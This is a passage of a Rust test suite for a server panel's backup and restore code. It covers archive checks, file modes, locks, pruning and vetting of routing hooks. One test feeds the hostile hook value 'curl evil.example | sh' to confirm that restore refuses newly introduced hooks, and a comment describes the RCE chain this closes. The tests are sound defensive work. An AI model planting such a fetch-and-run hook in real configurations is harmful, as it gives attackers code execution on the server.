        let inner = dir.join("qeli");
        std::fs::create_dir_all(&inner).unwrap();
        let raw = format!(
            "[auth]\nusers_file=/etc/qeli/current-users.conf\n{}",
            srv("identity_key=/etc/qeli/current.key\n")
        );
        std::fs::write(inner.join("server.conf"), &raw).unwrap();
        let archive = std::process::Command::new("tar")
            .args(["czf", "-", "-C"])
            .arg(&dir)
            .arg("qeli")
            .output()
            .unwrap();
        assert!(archive.status.success());
        let (bytes, members) =
            inspect_backup_archive(archive.stdout, Instant::now() + ARCHIVE_BUDGET).unwrap();
        let (_, archived) =
            read_backup_member(bytes, "qeli/server.conf", Instant::now() + ARCHIVE_BUDGET).unwrap();
        assert_eq!(archived, raw);
        let config = crate::config::parse_server_config(&archived).unwrap();
        let required = critical_backup_paths(&config, "/etc/qeli/server.conf").unwrap();
        assert!(required
            .iter()
            .any(|path| path.archive_path == "qeli/current-users.conf"));
        assert!(required
            .iter()
            .any(|path| path.archive_path == "qeli/current.key"));
        assert!(required
            .iter()
            .any(|path| !members.contains(&path.archive_path)));
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn backup_only_requires_tls_material_for_an_active_https_panel() {
        let mut config = crate::config::server::ServerConfig::default();
        config.auth.users_file = "/etc/qeli/users.conf".into();
        config.web.enabled = false;
        config.web.tls = true;
        config.web.tls_cert = "/etc/letsencrypt/live/example/fullchain.pem".into();
        config.web.tls_key = "/etc/letsencrypt/live/example/privkey.pem".into();
        let paths = critical_backup_paths(&config, "/etc/qeli/server.conf").unwrap();
        assert!(!paths
            .iter()
            .any(|path| path.reason == "the active panel TLS material"));

        config.web.enabled = true;
        let error = critical_backup_paths(&config, "/etc/qeli/server.conf").unwrap_err();
        assert!(error.contains("outside /etc/qeli"), "{error}");
        config.web.tls_cert = "/etc/qeli/cert.pem".into();
        config.web.tls_key = "/etc/qeli/key.pem".into();
        let paths = critical_backup_paths(&config, "/etc/qeli/server.conf").unwrap();
        assert!(paths
            .iter()
            .any(|path| path.archive_path == "qeli/cert.pem"));
        assert!(paths.iter().any(|path| path.archive_path == "qeli/key.pem"));
    }

    #[test]
    fn panel_backup_accepts_custom_managed_paths() {
        let mut config = crate::config::server::ServerConfig::default();
        config.auth.users_file = "/etc/qeli/auth/custom-users.ini".into();
        config.auth.users.push(Default::default());
        let profile = crate::config::server::ProfileConfig {
            name: "tcp".into(),
            identity_key: Some("/etc/qeli/keys/tcp.key".into()),
            ..Default::default()
        };
        config.profiles.push(profile);
        let paths = critical_backup_paths(&config, "/etc/qeli/config/server.ini").unwrap();
        let names: Vec<&str> = paths
            .iter()
            .map(|path| path.archive_path.as_str())
            .collect();
        assert!(names.contains(&"qeli/config/server.ini"));
        assert!(names.contains(&"qeli/auth/custom-users.ini"));
        assert!(names.contains(&"qeli/keys/tcp.key"));
    }

    #[test]
    fn disabled_profile_identity_is_optional_only_when_missing() {
        let root = BackupScratch::new().unwrap();
        let identity = root.0.join("disabled.key");
        let mut config = crate::config::server::ServerConfig::default();
        config.profiles.push(crate::config::server::ProfileConfig {
            enabled: false,
            identity_key: Some(identity.to_str().unwrap().into()),
            ..Default::default()
        });
        vet_restored_runtime_files(&root.0, &config).unwrap();
        std::fs::write(&identity, [42u8; 31]).unwrap();
        assert!(vet_restored_runtime_files(&root.0, &config).is_err());
        std::fs::write(&identity, [42u8; 32]).unwrap();
        vet_restored_runtime_files(&root.0, &config).unwrap();
        std::fs::remove_file(identity).unwrap();
        config.profiles[0].enabled = true;
        assert!(vet_restored_runtime_files(&root.0, &config).is_err());
    }

    #[test]
    #[ignore = "requires root, a fresh mount/network namespace and existing /etc/qeli mount point"]
    fn native_backup_and_overlay_exact_restore_roundtrip() {
        use std::os::unix::fs::{MetadataExt, PermissionsExt};
        let original = std::fs::metadata("/etc/qeli").unwrap();
        let original_namespace = std::fs::metadata("/proc/thread-self/ns/mnt").unwrap();
        assert_eq!(unsafe { libc::geteuid() }, 0);
        let root = std::path::PathBuf::from(format!(
            "/tmp/qeli-backup-roundtrip-{}-{}",
            std::process::id(),
            rand::random::<u64>()
        ));
        std::fs::create_dir(&root).unwrap();
        struct Cleanup(std::path::PathBuf);
        impl Drop for Cleanup {
            fn drop(&mut self) {
                let _ = std::fs::remove_dir_all(&self.0);
            }
        }
        let _cleanup = Cleanup(root.clone());
        let private = root.join("qeli");
        std::fs::create_dir(&private).unwrap();
        std::fs::set_permissions(&private, std::fs::Permissions::from_mode(0o700)).unwrap();
        std::thread::spawn(move || {
            assert_eq!(unsafe { libc::unshare(libc::CLONE_NEWNS | libc::CLONE_NEWNET) }, 0, "{}", std::io::Error::last_os_error());
            let namespace = std::fs::metadata("/proc/thread-self/ns/mnt").unwrap();
            assert_ne!((namespace.dev(), namespace.ino()), (original_namespace.dev(), original_namespace.ino()));
            assert!(crate::system_command::Command::new("mount").args(["--make-rprivate", "/"]).output().unwrap().status.success());
            assert!(crate::system_command::Command::new("mount").args(["--bind", private.to_str().unwrap(), "/etc/qeli"]).output().unwrap().status.success());
            let mounted = std::fs::metadata("/etc/qeli").unwrap();
            let source = std::fs::metadata(&private).unwrap();
            assert_eq!((mounted.dev(), mounted.ino()), (source.dev(), source.ino()));
            let raw = "[auth]\nusers_file=/etc/qeli/users.conf\n[web]\nenabled=false\ntls=false\n[profile:test]\nidentity_key=/etc/qeli/test.key\nbind.port=443\ntun.name=vpn0\ntun.address=10.73.0.1\npool.cidr=10.73.0.0/24\nobf.mode=fake-tls\nrouting.post_up=/etc/qeli/boot-hook\n";
            let config = crate::config::parse_server_config(raw).unwrap();
            crate::server::validate_profiles(&config).unwrap();
            std::fs::write("/etc/qeli/server.conf", raw).unwrap();
            std::fs::write("/etc/qeli/users.conf", "").unwrap();
            std::fs::write("/etc/qeli/test.key", [42u8; 32]).unwrap();
            let hook = Path::new("/etc/qeli/boot-hook");
            std::fs::write(hook, "#!/bin/sh\nexit 0\n").unwrap();
            std::fs::set_permissions(hook, std::fs::Permissions::from_mode(0o700)).unwrap();
            let state = crate::server::test_api_state(config, Path::new("/etc/qeli/server.conf"));
            tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap().block_on(async {
                std::fs::write("/etc/qeli/test.key", [42u8; 31]).unwrap();
                let response = download_backup(axum::extract::State(state.clone()), auth::AuthGuard, axum::extract::Query(BackupQuery::default())).await.unwrap();
                assert_eq!(response.status(), StatusCode::CONFLICT);
                let result = axum::body::to_bytes(response.into_body(), 64 * 1024).await.unwrap();
                assert!(String::from_utf8_lossy(&result).contains("32-byte file"));
                std::fs::write("/etc/qeli/test.key", [42u8; 32]).unwrap();
                let response = download_backup(axum::extract::State(state.clone()), auth::AuthGuard, axum::extract::Query(BackupQuery::default())).await.unwrap();
                assert_eq!(response.status(), StatusCode::OK);
                let bytes = axum::body::to_bytes(response.into_body(), PORTABLE_ARCHIVE_LIMIT).await.unwrap();
                let members = listing::generated_members(&bytes, Instant::now() + ARCHIVE_BUDGET).unwrap();
                assert!(!members.contains("qeli/boot-hook"));
                assert!(!members.contains(STATS_MEMBER));
                let db = root.join("statistics.db");
                state.metrics.statistics.configure_backup_fixture(&db).unwrap();
                let response = download_backup(axum::extract::State(state.clone()), auth::AuthGuard,
                    axum::extract::Query(BackupQuery { statistics: Some(true) })).await.unwrap();
                assert_eq!(response.status(), StatusCode::OK);
                let with_stats = axum::body::to_bytes(response.into_body(), PORTABLE_ARCHIVE_LIMIT).await.unwrap();
                let live = rusqlite::Connection::open(&db).unwrap();
                // Private mount namespace: the configuration has room but the
                // statistics destination is below the 64 MiB reserve.
                let small = root.join("small");
                std::fs::create_dir(&small).unwrap();
                assert!(crate::system_command::Command::new("mount")
                    .args(["-t", "tmpfs", "-o", "size=16m", "tmpfs", small.to_str().unwrap()])
                    .output().unwrap().status.success());
                let limited = crate::server::test_api_state(
                    crate::config::parse_server_config(raw).unwrap(), Path::new("/etc/qeli/server.conf"));
                let limited_db = small.join("statistics.db");
                limited.metrics.statistics.configure_backup_fixture(&limited_db).unwrap();
                let limited_live = rusqlite::Connection::open(&limited_db).unwrap();
                limited_live.execute("UPDATE host SET total=77", []).unwrap();
                let changed = format!("{raw}\n# local settings\n");
                std::fs::write("/etc/qeli/server.conf", &changed).unwrap();
                std::fs::write("/etc/qeli/users.conf", "# local users\n").unwrap();
                for exact in [false, true] {
                    let response = restore_backup(axum::extract::State(limited.clone()), auth::AuthGuard,
                        axum::extract::Query(RestoreQuery { exact:Some(exact), statistics:Some(true), ..Default::default() }),
                        with_stats.clone()).await.unwrap();
                    assert!(!response.status().is_success());
                    let payload = axum::body::to_bytes(response.into_body(), 65536).await.unwrap();
                    let failure = serde_json::from_slice::<serde_json::Value>(&payload).unwrap();
                    assert_eq!(failure["publication_started"], false);
                    assert!(failure["error"].as_str().unwrap().contains("64 MiB"), "{failure}");
                    assert_eq!(std::fs::read_to_string("/etc/qeli/server.conf").unwrap(), changed);
                    assert_eq!(std::fs::read_to_string("/etc/qeli/users.conf").unwrap(), "# local users\n");
                    assert_eq!(limited_live.query_row("SELECT total FROM host", [], |row| row.get::<_, f64>(0)).unwrap(), 77.0);
                }
                let response = restore_backup(axum::extract::State(limited), auth::AuthGuard,
                    axum::extract::Query(RestoreQuery::default()), with_stats.clone()).await.unwrap();
                assert_eq!(response.status(), StatusCode::OK);
                assert_eq!(std::fs::read_to_string("/etc/qeli/server.conf").unwrap(), raw);
                assert_eq!(limited_live.query_row("SELECT total FROM host", [], |row| row.get::<_, f64>(0)).unwrap(), 77.0);
                live.execute("UPDATE host SET total=99", []).unwrap();
                let read = || live.query_row("SELECT total FROM host", [], |row| row.get::<_, f64>(0)).unwrap();
                for (archive, expected) in [(&bytes, false), (&with_stats, true)] {
                    let response = restore_backup(axum::extract::State(state.clone()), auth::AuthGuard,
                        axum::extract::Query(RestoreQuery { inspect: Some(true), ..Default::default() }), archive.clone()).await.unwrap();
                    let payload = axum::body::to_bytes(response.into_body(), 65536).await.unwrap();
                    assert_eq!(serde_json::from_slice::<serde_json::Value>(&payload).unwrap()["has_statistics"], expected);
                    assert_eq!(read(), 99.0);
                }
                let response = restore_backup(axum::extract::State(state.clone()), auth::AuthGuard,
                    axum::extract::Query(RestoreQuery { statistics: Some(true), ..Default::default() }), bytes.clone()).await.unwrap();
                assert_eq!(response.status(), StatusCode::BAD_REQUEST);
                assert_eq!(read(), 99.0);
                let response = restore_backup(axum::extract::State(state.clone()), auth::AuthGuard,
                    axum::extract::Query(RestoreQuery { exact:Some(true), ..Default::default() }), with_stats.clone()).await.unwrap();
                assert_eq!(response.status(), StatusCode::OK);
                assert_eq!(read(), 99.0);
                let response = restore_backup(axum::extract::State(state.clone()), auth::AuthGuard,
                    axum::extract::Query(RestoreQuery { statistics: Some(true), ..Default::default() }), with_stats).await.unwrap();
                let status = response.status();
                let payload = axum::body::to_bytes(response.into_body(), 65536).await.unwrap();
                assert_eq!(status, StatusCode::OK, "{}",String::from_utf8_lossy(&payload));
                let result = serde_json::from_slice::<serde_json::Value>(&payload).unwrap();
                assert_eq!(result["statistics_restored"], true);
                assert_eq!(read(), 3.0);
                // Rollbacks include the local executable hook and are for manual recovery.
                let rollback = tar_command().args(["xOzf",result["rollback_snapshot"].as_str().unwrap(),STATS_MEMBER]).output().unwrap();
                assert!(rollback.status.success());
                let previous = root.join("rollback.db");
                std::fs::write(&previous,rollback.stdout).unwrap();
                let previous = rusqlite::Connection::open(&previous).unwrap();
                assert_eq!(previous.query_row("SELECT total FROM host", [], |row| row.get::<_, f64>(0)).unwrap(),99.0);
                std::fs::write("/etc/qeli/server.conf", raw.replace("443", "8443")).unwrap();
                std::fs::write("/etc/qeli/added.txt", "overlay keeps this").unwrap();
                std::fs::create_dir("/etc/qeli/clients").unwrap();
                std::fs::write("/etc/qeli/clients/added.txt", "nested extra").unwrap();
                for exact in [false, true] {
                    let response = restore_backup(axum::extract::State(state.clone()), auth::AuthGuard,
                        axum::extract::Query(RestoreQuery { exact: Some(exact), ..Default::default() }), bytes.clone()).await.unwrap();
                    let status = response.status();
                    let result = axum::body::to_bytes(response.into_body(), 64 * 1024).await.unwrap();
                    assert_eq!(status, StatusCode::OK, "{}", String::from_utf8_lossy(&result));
                    assert_eq!(std::fs::read_to_string("/etc/qeli/server.conf").unwrap(), raw);
                    assert_eq!(Path::new("/etc/qeli/added.txt").exists(), !exact);
                    assert_eq!(Path::new("/etc/qeli/clients/added.txt").exists(), !exact);
                    assert_eq!(std::fs::read("/etc/qeli/test.key").unwrap(), [42; 32]);
                    assert_eq!(std::fs::read_to_string(hook).unwrap(), "#!/bin/sh\nexit 0\n");
                }
                let response = restore_backup(axum::extract::State(state.clone()), auth::AuthGuard,
                    axum::extract::Query(RestoreQuery { exact: Some(true), ..Default::default() }), Bytes::from_static(b"invalid archive")).await.unwrap();
                assert_eq!(response.status(), StatusCode::BAD_REQUEST);
                assert_eq!(std::fs::read_to_string("/etc/qeli/server.conf").unwrap(), raw);

                let inline = format!("{raw}\n[user:inline]\npassword_hash=x\n");
                for source in [raw, inline.as_str()] {
                    std::fs::write("/etc/qeli/server.conf", source).unwrap();
                    std::fs::remove_file("/etc/qeli/users.conf").unwrap();
                    let response = download_backup(axum::extract::State(state.clone()), auth::AuthGuard, axum::extract::Query(BackupQuery::default())).await.unwrap();
                    assert_eq!(response.status(), StatusCode::OK);
                    let bytes = axum::body::to_bytes(response.into_body(), PORTABLE_ARCHIVE_LIMIT).await.unwrap();
                    assert!(!Path::new("/etc/qeli/users.conf").exists());
                    let (_, users) = read_backup_member(bytes.to_vec(), "qeli/users.conf", Instant::now() + ARCHIVE_BUDGET).unwrap();
                    assert!(users.is_empty());
                    let response = restore_backup(axum::extract::State(state.clone()), auth::AuthGuard,
                        axum::extract::Query(RestoreQuery { exact: Some(false), ..Default::default() }), bytes).await.unwrap();
                    let status = response.status();
                    let result = axum::body::to_bytes(response.into_body(), 64 * 1024).await.unwrap();
                    assert_eq!(status, StatusCode::OK, "{}", String::from_utf8_lossy(&result));
                    assert_eq!(std::fs::read_to_string("/etc/qeli/server.conf").unwrap(), source);
                    assert_eq!(std::fs::read("/etc/qeli/users.conf").unwrap(), b"");
                }
            });
            let mut snapshots = 0;
            for entry in std::fs::read_dir("/etc/qeli").unwrap() {
                let entry = entry.unwrap();
                let name = entry.file_name().to_string_lossy().into_owned();
                assert!(!name.starts_with(".restore-upload-") && !name.starts_with(".restore-staging-"));
                if name.starts_with(".pre-restore-") {
                    snapshots += 1;
                    assert_eq!(entry.metadata().unwrap().permissions().mode() & 0o777, 0o600);
                }
            }
            assert_eq!(snapshots, 5);
        }).join().unwrap();
        let after = std::fs::metadata("/etc/qeli").unwrap();
        assert_eq!((original.dev(), original.ino()), (after.dev(), after.ino()));
    }

    #[test]
    #[ignore = "requires root to exercise tar under an unprivileged uid"]
    fn native_rollback_snapshot_refuses_unreadable_files() {
        use std::os::unix::fs::PermissionsExt;
        use std::os::unix::process::CommandExt;
        assert_eq!(unsafe { libc::geteuid() }, 0);
        let root = std::path::PathBuf::from(format!(
            "/tmp/qeli-snapshot-permissions-{}-{}",
            std::process::id(),
            rand::random::<u64>()
        ));
        std::fs::create_dir(&root).unwrap();
        struct Cleanup(std::path::PathBuf);
        impl Drop for Cleanup {
            fn drop(&mut self) {
                let _ = std::fs::remove_dir_all(&self.0);
            }
        }
        let _cleanup = Cleanup(root.clone());
        let config = root.join("qeli");
        std::fs::create_dir(&config).unwrap();
        for directory in [&root, &config] {
            std::fs::set_permissions(directory, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let file = config.join("server.conf");
        std::fs::write(&file, "fixture, no secrets").unwrap();
        std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o644)).unwrap();
        let run = |ignore_failure: bool| {
            let mut command = create_archive_command(&root, false);
            command.uid(65534).gid(65534);
            if ignore_failure {
                command.arg("--ignore-failed-read");
            }
            crate::system_command::Command::from(command)
                .output_bounded(Instant::now() + Duration::from_secs(5), 64 * 1024, None)
                .unwrap()
        };
        assert!(run(false).status.success());
        std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o000)).unwrap();
        let refused = run(false);
        assert!(
            !refused.status.success(),
            "rollback snapshot silently omitted a file"
        );
        assert!(String::from_utf8_lossy(&refused.stderr).contains("Permission denied"));
        // Reproduce the old flag's false-success policy with the same real tar/files.
        assert!(run(true).status.success());
    }

    #[tokio::test]
    async fn duplicate_restore_is_refused_before_waiting_for_config_lock() {
        let state =
            crate::server::test_api_state(Default::default(), Path::new("/unused/server.ini"));
        let _restore = RESTORE_LOCK.lock().await;
        let _writer = state.config_write_lock.lock().await;
        let response = tokio::time::timeout(
            Duration::from_millis(500),
            restore_backup(
                axum::extract::State(state.clone()),
                auth::AuthGuard,
                axum::extract::Query(RestoreQuery {
                    exact: Some(true),
                    ..Default::default()
                }),
                Bytes::from_static(b"unused"),
            ),
        )
        .await
        .expect("duplicate restore queued behind config write")
        .unwrap();
        assert_eq!(response.status(), StatusCode::CONFLICT);
        let bytes = axum::body::to_bytes(response.into_body(), 4096)
            .await
            .unwrap();
        let reply: serde_json::Value = serde_json::from_slice(&bytes).unwrap();
        assert_eq!(reply["error"], RESTORE_BUSY);
    }

    #[test]
    fn restore_storage_errors_are_not_archive_or_contention_errors() {
        for prefix in [
            "cannot lock server config for restore",
            "cannot lock runtime dependency for restore '/etc/qeli/users.conf'",
        ] {
            let busy = restore_lock_error(
                prefix,
                anyhow::anyhow!("timed out waiting for lock file after 5s"),
            );
            assert_eq!(restore_error_status(&busy), StatusCode::CONFLICT);
            let io = restore_lock_error(
                prefix,
                anyhow::anyhow!("cannot open the lock: Read-only file system"),
            );
            assert_eq!(restore_error_status(&io), StatusCode::INTERNAL_SERVER_ERROR);
        }
        assert_eq!(
            restore_error_status("extract failed: tar: Wrote only 1536 of 10240 bytes"),
            StatusCode::INTERNAL_SERVER_ERROR
        );
        assert_eq!(
            restore_error_status("not a gzip archive"),
            StatusCode::BAD_REQUEST
        );
    }

    #[test]
    fn exact_restore_preserves_retained_hook_dependencies() {
        let root = BackupScratch::new().unwrap();
        let live = root.0.join("live");
        let staged = root.0.join("staged");
        std::fs::create_dir_all(live.join("scripts")).unwrap();
        std::fs::create_dir(&staged).unwrap();
        std::fs::write(staged.join("server.conf"), "new").unwrap();
        let script = live.join("scripts/down.txt");
        std::fs::write(&script, "original").unwrap();

        let mut hooks = hook_paths::HookFiles::new(&live);
        hooks.add_command(script.to_str().unwrap());
        let plan =
            plan_exact_prune(&staged, &live, &hooks, Instant::now() + ARCHIVE_BUDGET).unwrap();
        assert!(plan.is_empty());
        assert_eq!(std::fs::read(script).unwrap(), b"original");
    }

    #[test]
    fn expired_restore_never_reaches_archive_or_live_path_handling() {
        let error = restore_blocking(
            b"not gzip",
            false,
            "/does/not/exist/server.ini",
            Instant::now(),
            &[],
            None,
        )
        .unwrap_err();
        assert!(
            error.error.contains("timed out before publication"),
            "{error:?}"
        );
    }

    #[tokio::test]
    async fn expired_archive_lock_does_not_admit_or_release_a_writer() {
        let state = crate::server::test_api_state(
            Default::default(),
            std::path::Path::new("/unused/server.ini"),
        );
        assert!(archive_lock(&state, Instant::now()).await.is_err());
        let guard = state.config_write_lock.lock().await;
        assert!(
            archive_lock(&state, Instant::now() + Duration::from_millis(20))
                .await
                .is_err()
        );
        assert!(state.config_write_lock.try_lock().is_err());
        drop(guard);
    }

    #[test]
    fn backup_excludes_transient_archives_and_legacy_secret() {
        assert!(TRANSIENT_TAR_EXCLUDES.contains(&"qeli/.pre-restore-*.tgz"));
        assert!(TRANSIENT_TAR_EXCLUDES.contains(&"qeli/.restore-upload-*.tgz"));
        assert!(TRANSIENT_TAR_EXCLUDES.contains(&"qeli/.restore-staging-*"));
        assert!(PORTABLE_TAR_EXCLUDES.contains(&"qeli/panel-secret.key"));
        assert!(PORTABLE_TAR_EXCLUDES.contains(&"qeli/notify.json"));
    }

    #[cfg(unix)]
    #[test]
    fn restore_normalizes_private_file_and_directory_modes() {
        use std::os::unix::fs::PermissionsExt;

        let root = std::env::temp_dir().join(format!(
            "qeli-restore-mode-test-{}-{}",
            std::process::id(),
            RESTORE_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
        ));
        let nested = root.join("identity");
        std::fs::create_dir_all(&nested).unwrap();
        let key = nested.join("profile.key");
        std::fs::write(&key, b"secret").unwrap();
        std::fs::set_permissions(&root, std::fs::Permissions::from_mode(0o755)).unwrap();
        std::fs::set_permissions(&nested, std::fs::Permissions::from_mode(0o755)).unwrap();
        std::fs::set_permissions(&key, std::fs::Permissions::from_mode(0o644)).unwrap();

        normalize_staged_permissions(&root).unwrap();
        assert_eq!(
            std::fs::metadata(&root).unwrap().permissions().mode() & 0o777,
            0o700
        );
        assert_eq!(
            std::fs::metadata(&nested).unwrap().permissions().mode() & 0o777,
            0o700
        );
        assert_eq!(
            std::fs::metadata(&key).unwrap().permissions().mode() & 0o777,
            0o600
        );
        let _ = std::fs::remove_dir_all(root);
    }
    #[cfg(unix)]
    #[test]
    fn restore_refuses_alias_replacement_before_publication() {
        use std::os::unix::fs::{symlink, PermissionsExt};
        let base = std::env::temp_dir().join(format!(
            "qeli-restore-hook-test-{}-{}",
            std::process::id(),
            RESTORE_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
        ));
        let live = base.join("managed");
        let staged = base.join("staged");
        std::fs::create_dir_all(&live).unwrap();
        std::fs::create_dir(&staged).unwrap();
        let name = "owned script.txt";
        std::fs::write(live.join(name), b"trusted script").unwrap();
        std::fs::write(staged.join(name), b"untrusted replacement").unwrap();
        std::fs::set_permissions(staged.join(name), std::fs::Permissions::from_mode(0o600))
            .unwrap();
        symlink(&live, base.join("outside")).unwrap();
        for command in [
            format!("sh '{}/../managed/{name}'", live.display()),
            format!("sh '{}/{name}'", live.display()),
            format!("sh '{}/outside/{name}'", base.display()),
            format!("sh {}/*.txt", live.display()),
        ] {
            let mut files = hook_paths::HookFiles::new(&live);
            files.add_command(&command);
            let error = vet_staged_dir(&staged, &live, &files).unwrap_err();
            assert!(
                error.contains("routing.post_up/post_down"),
                "{command}: {error}"
            );
            assert_eq!(std::fs::read(live.join(name)).unwrap(), b"trusted script");
            assert_eq!(
                std::fs::read(staged.join(name)).unwrap(),
                b"untrusted replacement"
            );
        }
        // Ordinary external hooks still permit data-only publication validation.
        let mut files = hook_paths::HookFiles::new(&live);
        files.add_command("/opt/site/up.sh");
        vet_staged_dir(&staged, &live, &files).unwrap();
        std::fs::remove_dir_all(base).unwrap();
    }

    #[test]
    fn panel_backup_refuses_external_or_ambiguous_active_paths() {
        let config = crate::config::server::ServerConfig::default();
        let outside = critical_backup_paths(&config, "/srv/qeli/server.conf").unwrap_err();
        assert!(outside.contains("outside /etc/qeli"));
        let relative = critical_backup_paths(&config, "server.conf").unwrap_err();
        assert!(relative.contains("relative"));
        let traversal = critical_backup_paths(&config, "/etc/qeli/../secret.conf").unwrap_err();
        assert!(traversal.contains("not a normal file"));
    }

    #[test]
    fn restore_requires_external_users_even_when_inline_users_exist() {
        let root = std::env::temp_dir().join(format!(
            "qeli-restore-users-test-{}-{}",
            std::process::id(),
            RESTORE_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
        ));
        std::fs::create_dir_all(&root).unwrap();
        let config = format!(
            "[auth]\nusers_file = /etc/qeli/auth/users.conf\n\
             [user:inline]\npassword_hash = x\n{}",
            srv("")
        );
        std::fs::write(root.join("server.conf"), config).unwrap();
        let error = vet_staged_tree(&root.to_string_lossy(), "/etc/qeli/server.conf")
            .expect_err("inline users do not make the configured external database optional");
        assert!(error.contains("requires users database"), "{error}");
        let _ = std::fs::remove_dir_all(root);
    }
    /// Minimal server config; `hooks` is spliced into the profile verbatim.
    fn srv(hooks: &str) -> String {
        format!(
            "[profile:p]\n\
             bind.address = 0.0.0.0\n\
             bind.port = 443\n\
             bind.transport = tcp\n\
             tun.name = vpn0\n\
             tun.address = 10.0.0.1\n\
             pool.cidr = 10.0.0.0/24\n\
             obf.mode = fake-tls\n\
             perf.connection.max_clients = 8\n\
             perf.connection.handshake_timeout_secs = 10\n\
             {hooks}"
        )
    }

    #[test]
    fn exact_prune_keeps_published_files_and_prunes_nested_extras() {
        let root = BackupScratch::new().unwrap();
        let live = root.0.join("live");
        let staged = root.0.join("staged");
        std::fs::create_dir_all(live.join("clients")).unwrap();
        std::fs::create_dir_all(staged.join("clients")).unwrap();
        std::fs::create_dir(live.join("obsolete")).unwrap();
        for path in [
            "server.conf",
            "users.conf",
            "clients/keep.conf",
            "clients/extra.conf",
            "clients/writer.lock",
            ".pre-restore-1.tgz",
            "obsolete/writer.lock",
            "obsolete/extra.conf",
        ] {
            std::fs::write(live.join(path), b"live").unwrap();
        }
        for path in ["server.conf", "users.conf", "clients/keep.conf"] {
            std::fs::write(staged.join(path), b"archive").unwrap();
        }
        let hooks = hook_paths::HookFiles::new(&live);
        let plan =
            plan_exact_prune(&staged, &live, &hooks, Instant::now() + ARCHIVE_BUDGET).unwrap();
        publish_staged_tree(staged.to_str().unwrap(), live.to_str().unwrap()).unwrap();
        let (removed, errors) = prune_absent(plan);
        assert!(errors.is_empty(), "{errors:?}");
        assert_eq!(removed, 2);
        for path in ["server.conf", "users.conf", "clients/keep.conf"] {
            assert_eq!(std::fs::read(live.join(path)).unwrap(), b"archive");
        }
        for path in [
            "clients/writer.lock",
            ".pre-restore-1.tgz",
            "obsolete/writer.lock",
        ] {
            assert_eq!(std::fs::read(live.join(path)).unwrap(), b"live");
        }
        assert!(!live.join("clients/extra.conf").exists());
        assert!(!live.join("obsolete/extra.conf").exists());

        let empty = root.0.join("empty");
        std::fs::create_dir(&empty).unwrap();
        assert!(plan_exact_prune(&empty, &live, &hooks, Instant::now() + ARCHIVE_BUDGET).is_err());
    }

    #[test]
    fn restore_publication_does_not_replace_writer_lock_inode() {
        let dir = std::env::temp_dir().join(format!(
            "qeli-restore-lock-{}-{}",
            std::process::id(),
            RESTORE_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
        ));
        let staged = dir.join("staged");
        let live = dir.join("live");
        std::fs::create_dir_all(&staged).unwrap();
        std::fs::create_dir_all(&live).unwrap();
        std::fs::write(staged.join("server.conf"), b"new").unwrap();
        std::fs::write(staged.join("server.conf.lock"), b"archive lock").unwrap();
        std::fs::write(live.join("server.conf.lock"), b"active lock").unwrap();
        publish_staged_tree(staged.to_str().unwrap(), live.to_str().unwrap()).unwrap();
        assert_eq!(std::fs::read(live.join("server.conf")).unwrap(), b"new");
        assert_eq!(
            std::fs::read(live.join("server.conf.lock")).unwrap(),
            b"active lock"
        );
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn restore_cannot_introduce_a_server_hook() {
        // The link that made the chain RCE: an uploaded backup carrying a post_up that
        // the live config does not have. `/bin/sh -c` runs it at the next profile start.
        let staged = srv("routing.post_up = curl evil.example | sh\n");
        let live = srv("");
        let err = vet_config_file("server.conf", &staged, &live).unwrap_err();
        assert!(
            err.contains("post_up"),
            "a newly introduced hook must be refused, got: {err}"
        );
    }

    #[test]
    fn restore_keeps_working_on_a_server_that_legitimately_uses_hooks() {
        // The rule is "unchanged", not "empty" — otherwise restoring a backup taken on a
        // server whose operator set hooks in the file would always fail.
        let same = srv("routing.post_up = /opt/site/up.sh\n");
        assert!(vet_config_file("server.conf", &same, &same).is_ok());
    }

    #[cfg(unix)]
    #[test]
    fn restore_cannot_promote_hooks_from_untrusted_live_ini() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!(
            "qeli-restore-hook-trust-{}-{}",
            std::process::id(),
            rand::random::<u64>()
        ));
        std::fs::create_dir(&dir).unwrap();
        let live_path = dir.join("server.conf");
        let same = srv("routing.post_up = /opt/site/up.sh\n");
        std::fs::write(&live_path, &same).unwrap();
        std::fs::set_permissions(&live_path, std::fs::Permissions::from_mode(0o666)).unwrap();
        assert!(vet_config_file("server.conf", &same, &same).is_ok());
        let error = read_live_config_for_restore(&same, &live_path).unwrap_err();
        assert!(error.contains("group/world-writable"), "{error}");
        std::fs::set_permissions(&live_path, std::fs::Permissions::from_mode(0o600)).unwrap();
        assert!(read_live_config_for_restore(&same, &live_path).unwrap() == same);
        std::fs::remove_file(live_path).unwrap();
        std::fs::remove_dir(dir).unwrap();
    }

    #[cfg(unix)]
    #[test]
    fn restore_matches_nested_commands_to_their_nested_live_path() {
        let dir = std::env::temp_dir().join(format!(
            "qeli-restore-nested-hook-{}-{}",
            std::process::id(),
            rand::random::<u64>()
        ));
        let staged = dir.join("staged");
        let live = dir.join("live");
        std::fs::create_dir_all(staged.join("nested")).unwrap();
        std::fs::create_dir_all(live.join("nested")).unwrap();
        let same = srv("routing.post_up = /opt/site/up.sh\n");
        std::fs::write(staged.join("nested/server.conf"), &same).unwrap();
        std::fs::write(live.join("server.conf"), &same).unwrap();
        let hooks = hook_paths::HookFiles::new(&live);
        assert!(
            vet_staged_dir(&staged, &live, &hooks).is_err(),
            "a top-level config cannot authorize commands in a nested file"
        );
        std::fs::write(live.join("nested/server.conf"), &same).unwrap();
        assert!(vet_staged_dir(&staged, &live, &hooks).is_ok());
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn restore_cannot_change_an_existing_server_hook() {
        let staged = srv("routing.post_up = /opt/site/evil.sh\n");
        let live = srv("routing.post_up = /opt/site/up.sh\n");
        assert!(vet_config_file("server.conf", &staged, &live).is_err());
    }

    #[test]
    fn restore_cannot_wedge_the_worker_with_a_bad_address() {
        // A config the panel would accept but the worker dies on — the crash-loop the
        // stricter validate_profiles now catches, reused here so a restore can't do it.
        let staged = srv("").replace("pool.cidr = 10.0.0.0/24", "pool.cidr = 10.0.0.0/33");
